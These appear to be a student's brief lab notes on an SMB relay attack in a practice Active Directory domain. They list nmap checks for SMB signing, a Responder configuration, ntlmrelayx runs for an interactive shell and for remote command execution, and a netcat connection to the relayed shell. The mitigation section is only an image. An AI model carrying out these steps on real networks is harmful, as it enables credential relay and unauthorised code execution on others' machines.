![[Pasted image 20250420191845.png]]

![[Pasted image 20250420192243.png]]

In kali:
- nmap --script=smb2-security-mode.nse -p445 dcip -Pn
- nmap --script=smb2-security-mode.nse -p445 domainpcip -Pn
- sudo mousepad /ec/responder/Responder.conf
- Switch off smb, http
- sudo responder -I eth0 -dwPv
- create a text file containing ip of both target domain pc machines
- ntlmrelayx.py -tf targets.txt -smb2support 
- Go to punisher machine to forcefully create a event:
- Take kali's ip
- In file explorer search for the ip address as //ip
- copy the hashes
- ntlmrelayx.py -tf targets.txt -smb2support  -i
- -i is for interactive mode which opens a shell on the target machine
- nc 127.0.0.1 11000
- shell got spawned
- help
- ntlmrelayx.py -tf targets.txt -smb2support  -c "whoami"

### SMB Relay Attacks Mitigation
![[Pasted image 20250420205018.png]]
